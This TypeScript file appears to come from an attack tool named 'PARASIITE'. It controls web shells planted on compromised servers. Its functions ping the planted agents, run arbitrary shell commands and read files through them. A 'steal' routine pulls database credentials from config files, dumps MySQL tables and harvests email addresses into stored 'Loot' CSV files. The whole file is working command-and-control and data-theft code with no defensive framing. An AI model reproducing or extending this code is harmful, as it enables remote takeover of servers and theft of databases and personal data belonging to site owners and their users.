/**
 * Server-side control of web agents: keyed JSON requests, task bookkeeping and
 * agent database theft → Loot (CSV files + SqlDump row).
 */

import { mkdir, writeFile } from "node:fs/promises";
import path from "node:path";
import { prisma } from "../db";
import { dumpDirectory } from "../exploits/db-dump";
import { createTask, finishTask, markAgentOffline, touchAgent, type WebAgent } from "./store";

export type AgentCallResult = { ok: boolean; data?: unknown; error?: string };

export async function agentCall(
  agent: WebAgent,
  params: Record<string, string>,
  timeoutMs = 25_000
): Promise<AgentCallResult> {
  const body = new URLSearchParams({ t: agent.token, ...params });
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  try {
    const res = await fetch(agent.url, {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "PARASIITE-Agent/1.0" },
      body: body.toString(),
      redirect: "follow",
      signal: controller.signal,
    });
    const text = await res.text();
    try {
      const j = JSON.parse(text) as { ok?: boolean; data?: unknown; error?: string };
      if (j && typeof j === "object" && "ok" in j) return { ok: !!j.ok, data: j.data, error: j.error };
    } catch {
      /* not JSON */
    }
    return { ok: false, error: `Agent returned a non-JSON response (HTTP ${res.status}): ${text.slice(0, 160)}` };
  } catch (e) {
    return { ok: false, error: (e as Error).message };
  } finally {
    clearTimeout(timer);
  }
}

/** Ping the agent, refresh its identity fields, mark ONLINE/OFFLINE. */
export async function pingAgent(agent: WebAgent): Promise<{ ok: boolean; error?: string; info?: Record<string, unknown> }> {
  const r = await agentCall(agent, { c: "ping" });
  if (!r.ok || !r.data || typeof r.data !== "object") {
    await markAgentOffline(agent.id);
    return { ok: false, error: r.error ?? "no ping payload" };
  }
  const d = r.data as Record<string, unknown>;
  const s = (k: string) => (typeof d[k] === "string" ? (d[k] as string) : null);
  await touchAgent(agent.id, {
    host: s("host"),
    os: s("os"),
    user: s("user"),
    cwd: s("cwd") ?? s("dir"),
    php: s("php"),
    software: s("software"),
    extra: JSON.stringify({ docroot: s("docroot"), disable: s("disable"), dir: s("dir") }).slice(0, 2000),
  });
  return { ok: true, info: d };
}

function csvCell(v: unknown): string {
  let s: string;
  if (v === null || v === undefined) s = "";
  else if (typeof v === "object") s = JSON.stringify(v);
  else s = String(v);
  s = s.replace(/\r?\n/g, " ");
  return /[",\r\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
}

type StealPayload = {
  config?: string | null;
  db?: { name?: string; host?: string; user?: string; prefix?: string };
  tables?: Array<{ name?: string; rows?: Array<Record<string, unknown>> }>;
  emails?: string[];
  allTables?: string[];
};

/**
 * Runs the agent's `steal` command (config-file credential discovery + local
 * MySQL dump) and stores the rows in Loot as CSV files + a SqlDump row.
 */
export async function stealDatabaseFromAgent(
  agent: WebAgent,
  opts: { userId: string; scanId?: string | null; findingId?: string | null; runId?: string | null }
): Promise<{ ok: boolean; error?: string; dumpId?: string; tables?: number; rows?: number; emails?: number; detail?: string }> {
  const r = await agentCall(agent, { c: "steal" }, 60_000);
  if (!r.ok || !r.data || typeof r.data !== "object") {
    await markAgentOffline(agent.id);
    return { ok: false, error: r.error ?? "no steal payload" };
  }
  await touchAgent(agent.id, {});
  const d = r.data as StealPayload;
  const tables = (d.tables ?? []).filter((t) => t && typeof t.name === "string" && Array.isArray(t.rows) && t.rows.length > 0);
  const emails = (d.emails ?? []).filter((e) => typeof e === "string" && e.includes("@"));
  if (!tables.length) {
    return { ok: false, error: "Connected to the database but no rows were returned.", detail: JSON.stringify(d.db ?? {}).slice(0, 200) };
  }

  const row = await prisma.sqlDump.create({
    data: {
      userId: opts.userId,
      scanId: opts.scanId ?? null,
      findingId: opts.findingId ?? null,
      runId: opts.runId ?? null,
      target: agent.url.slice(0, 400),
      kind: "SQL",
      profile: "FULL",
      database: (d.db?.name ?? "agent").slice(0, 60),
      status: "RUNNING",
      tablesJson: "[]",
      totalTables: 0,
      totalRows: 0,
      credentialRows: 0,
      bytes: 0,
    },
    select: { id: true },
  });
  const id = row.id;
  const dir = path.join(dumpDirectory(), id);
  await mkdir(dir, { recursive: true });
  const summaries: Array<{ table: string; rows: number; emails: number; bytes: number }> = [];
  let totalRows = 0;
  let bytes = 0;
  for (const t of tables) {
    const rows = (t.rows ?? []).slice(0, 500) as Array<Record<string, unknown>>;
    const cols = new Set<string>();
    for (const r2 of rows) for (const k of Object.keys(r2).slice(0, 80)) cols.add(k);
    const columns = [...cols].slice(0, 80);
    const lines = [columns.map(csvCell).join(",")];
    let tableEmails = 0;
    for (const r2 of rows) {
      lines.push(columns.map((c) => csvCell(r2[c])).join(","));
      for (const v of Object.values(r2)) if (typeof v === "string" && v.includes("@")) tableEmails++;
    }
    const csv = lines.join("\r\n") + "\r\n";
    const fname = `${String(t.name).replace(/[^A-Za-z0-9_-]/g, "_")}.csv`;
    await writeFile(path.join(dir, fname), csv, "utf8");
    totalRows += rows.length;
    bytes += Buffer.byteLength(csv);
    summaries.push({ table: String(t.name), rows: rows.length, emails: tableEmails, bytes: Buffer.byteLength(csv) });
  }
  if (emails.length) {
    const csv = ["email", ...new Set(emails.map((e) => e.toLowerCase()))].join("\r\n") + "\r\n";
    await writeFile(path.join(dir, "emails.csv"), csv, "utf8");
    bytes += Buffer.byteLength(csv);
  }
  const manifest = {
    kind: "AGENT_DB",
    url: agent.url,
    config: d.config ?? null,
    db: { name: d.db?.name ?? null, host: d.db?.host ?? null, user: d.db?.user ?? null },
    allTables: (d.allTables ?? []).slice(0, 60),
    tables: summaries,
    totalRows,
    uniqueEmails: emails.length,
    readAt: new Date().toISOString(),
    note: "Read via the deployed web agent (config-file DB credentials + local MySQL, capped at 120 rows / 8 tables).",
  };
  await writeFile(path.join(dir, "manifest.json"), JSON.stringify(manifest, null, 2), "utf8");
  bytes += Buffer.byteLength(JSON.stringify(manifest));
  await prisma.sqlDump.update({
    where: { id },
    data: {
      status: "DONE",
      database: (d.db?.name ?? summaries[0]?.table ?? "?").slice(0, 60),
      tablesJson: JSON.stringify(summaries),
      totalTables: summaries.length,
      totalRows,
      credentialRows: emails.length,
      bytes,
      finishedAt: new Date(),
    },
  });
  console.log(`[agent] dump ${id}: ${summaries.length} table(s), ${totalRows} rows, ${emails.length} emails from ${agent.url}`);
  return { ok: true, dumpId: id, tables: summaries.length, rows: totalRows, emails: emails.length, detail: JSON.stringify(d.db ?? {}) };
}

/** Generic task: run a command / read a file / list a directory through the agent. */
export async function runAgentAction(
  agent: WebAgent,
  kind: "EXEC" | "READ" | "LS",
  input: { command?: string; path?: string }
): Promise<{ ok: boolean; taskId: string; result?: string; error?: string }> {
  const c = kind === "EXEC" ? "exec" : kind === "READ" ? "read" : "ls";
  const params: Record<string, string> = { c };
  if (kind === "EXEC") params.x = (input.command ?? "").slice(0, 4000);
  if (kind === "READ" || kind === "LS") params.p = (input.path ?? "").slice(0, 1000);
  const taskId = await createTask(agent.id, kind, params);
  const r = await agentCall(agent, params, kind === "EXEC" ? 40_000 : 25_000);
  if (r.ok) {
    await touchAgent(agent.id, {});
    const text = JSON.stringify(r.data ?? {}).slice(0, 60_000);
    await finishTask(taskId, "DONE", text);
    return { ok: true, taskId, result: text };
  }
  await finishTask(taskId, "ERROR", (r.error ?? "agent call failed").slice(0, 4000));
  return { ok: false, taskId, error: r.error ?? "agent call failed" };
}
